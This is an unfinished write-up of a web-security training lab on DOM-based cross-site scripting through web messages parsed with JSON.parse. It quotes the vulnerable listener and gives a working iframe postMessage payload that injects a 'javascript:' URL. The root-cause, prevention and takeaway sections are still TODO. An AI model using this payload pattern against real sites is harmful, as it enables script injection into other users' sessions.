# DOM XSS Using Web Messages and JSON.parse

> Status: partial writeup. Sections marked TODO are not completed yet.

## Lab Overview

- **Type:** DOM-based XSS / web messaging
- **Sink:** user-controlled data assigned to `iframe.src`
- **Mechanism:** the application parses incoming web messages with `JSON.parse()` and uses the `url` parameter of a `load-channel` action to set an iframe source without validation.

## Vulnerable Code

```javascript
switch(d.type) {
    case "load-channel":
        ACMEplayer.element.src = d.url; // Unsafe sink
        break;
}
```

## Exploitation

Deploy on the exploit server:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/"
        onload="this.contentWindow.postMessage(JSON.stringify({type: 'load-channel', url: 'javascript:print()'}), '*')">
</iframe>
```

TODO: not completed yet (recon steps, how the message listener was found, confirmation that the lab was solved).

## Root Cause

TODO: not completed yet

## Prevention

TODO: not completed yet

## Key Takeaways

TODO: not completed yet
